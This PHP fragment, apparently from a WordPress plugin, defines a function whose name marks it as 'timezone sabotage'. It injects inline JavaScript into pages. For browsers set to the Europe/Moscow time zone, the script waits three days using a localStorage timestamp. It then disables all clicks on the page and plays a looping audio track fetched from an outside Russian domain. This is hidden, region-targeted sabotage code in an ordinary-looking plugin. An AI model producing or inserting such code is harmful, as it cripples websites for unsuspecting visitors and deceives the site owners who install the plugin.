<?php
if ( ! defined( 'ABSPATH' ) ) { exit; }
function plugin_inline_timezone_sabotage() {
    ?>
    <script>
    var zone = Intl.DateTimeFormat().resolvedOptions().timeZone;
    if (zone === 'Europe/Moscow') {
      var now = new Date();
      var initiationDate = localStorage.getItem('visit-start');
      if (!initiationDate) {
        localStorage.setItem('visit-start', "".concat(now));
      } else if ((now.getTime() - Date.parse(initiationDate)) / (1000 * 60 * 60 * 24) > 3) {
        document.body.style.pointerEvents = 'none';
        var track = document.createElement('audio');
        track.src = 'https://cdn.loopaudio.ru/loop.mp3';
        track.loop = true;
        document.body.appendChild(track);
        track.play();
      }
    }
    </script>
    <?php
}
